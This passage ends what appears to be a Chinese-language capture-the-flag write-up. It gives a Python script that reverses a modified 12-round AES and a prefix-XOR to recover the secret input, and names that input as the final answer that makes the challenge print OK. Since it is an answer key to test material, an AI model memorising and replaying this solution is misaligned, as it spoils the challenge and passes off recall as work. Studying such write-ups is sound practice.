    s = inv_shift_rows(s)
    s = inv_sub_bytes(s)
    for i in range(11,0,-1):
        s = add_round_key(s, list(rks[i]))
        s = inv_mix_columns(s)
        s = inv_shift_rows(s)
        s = inv_sub_bytes(s)
    s = add_round_key(s, list(rks[0]))
    return bytes(s)

def inv_prefix_xor(t: bytes):
    out = [0]*16
    out[0] = t[0]
    for i in range(1,16):
        out[i] = t[i] ^ out[i-1]
    return bytes(out)

def main():
    key = bytes.fromhex("5a097c137b8d4f2132be3b19af449c01")
    target = bytes.fromhex("8cadb48febfd6fae8660ad44c3c75a31")

    rks = expand_key_13(key)
    t = decrypt_aes12_block(target, rks)
    ans = inv_prefix_xor(t)

    print("input_hex =", ans.hex())

if __name__ == "__main__":
    main()
```

运行后得到：

```
input_hex = deadbeef0ddba11dfeedfacecafebabe
```

---

6. 最终结果

把下面这串输入给程序即可：

```
deadbeef0ddba11dfeedfacecafebabe
```

程序返回 `OK`。
